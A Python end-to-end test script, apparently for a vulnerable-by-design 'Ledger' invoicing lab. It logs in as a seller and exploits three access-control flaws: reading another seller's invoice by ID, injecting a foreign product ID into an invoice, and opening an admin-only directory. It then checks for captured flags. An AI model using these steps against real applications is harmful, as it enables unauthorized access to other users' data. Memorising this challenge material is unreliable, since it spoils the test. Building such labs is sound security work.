#!/usr/bin/env python3
"""Real HTTP journey against one target; no docker exec or target filesystem access."""
import http.cookiejar
import os
import urllib.request
import urllib.parse

BASE = os.environ.get("LEDGER_URL", "http://127.0.0.1:18000")
flags = {key: os.environ[key] for key in ("FLAG_INVOICE", "FLAG_INVENTORY", "FLAG_OFFICE")}

class Client:
    def __init__(self):
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar)
        )

    def request(self, path, data=None):
        body = urllib.parse.urlencode(data).encode() if data is not None else None
        req = urllib.request.Request(BASE + path, data=body)
        return self.opener.open(req, timeout=8).read().decode("utf-8", "replace")


seller = Client()
seller.request("/login", {"email": "alex@ledger.local", "password": "ledger2026"})

# Stage 1: authenticated horizontal access to another seller's invoice.
invoice = seller.request("/invoice/2")
assert flags["FLAG_INVOICE"] in invoice, "cross-seller invoice detail did not render the private customer record"
assert "Quarterly reconciliation" in invoice
print("Stage invoice: PASS (authenticated cross-seller invoice read)")

# Check that the normal seller workflow is usable and only lists owned products.
form = seller.request("/seller/invoices/create")
assert "Create New Invoice" in form and "customer_id" in form
assert "Website Maintenance" in form
assert "Restricted transfer" not in form, "foreign product leaked into the seller's normal product list"

# First create a legitimate invoice using the seller's own product.
seller.request("/seller/invoices/create", {
    "customer_id": "C001",
    "due_date": "2030-01-01",
    "product_1_id": "P001",
    "quantity_1": "1",
    "discount_1": "0",
})
own_invoice = seller.request("/invoice/3")
assert "Website Maintenance" in own_invoice, "normal invoice creation did not persist its own product"
assert "Northwind Workshop" in own_invoice
print("Stage normal business: PASS (own customer/product invoice created and displayed)")

# Stage 2: tamper with the product reference in that same business workflow.
seller.request("/seller/invoices/create", {
    "customer_id": "C001",
    "due_date": "2030-01-01",
    "product_1_id": "P003",
    "quantity_1": "1",
    "discount_1": "0",
})
foreign_invoice = seller.request("/invoice/4")
assert flags["FLAG_INVENTORY"] in foreign_invoice, "foreign product reference did not render the restricted product record"
print("Stage inventory: PASS (invoice accepted a foreign seller product ID)")

# Stage 3: authenticated seller reaches an administrator-only directory.
office = seller.request("/admin/sellers")
assert "Manage Sellers" in office
assert flags["FLAG_OFFICE"] in office, "seller directory did not render the confidential office record"
print("Stage office: PASS (seller role accessed the authenticated admin directory)")

# Mutating seller-management actions must remain admin-only.
edit_response = seller.request("/admin/sellers/S002/edit")
assert "Sign In" in edit_response or "Welcome Back" in edit_response, "seller unexpectedly reached admin edit form"
print("Stage authorization negative control: PASS (admin mutation remains role-protected)")
print("LEDGER_STAGED_E2E=PASS")
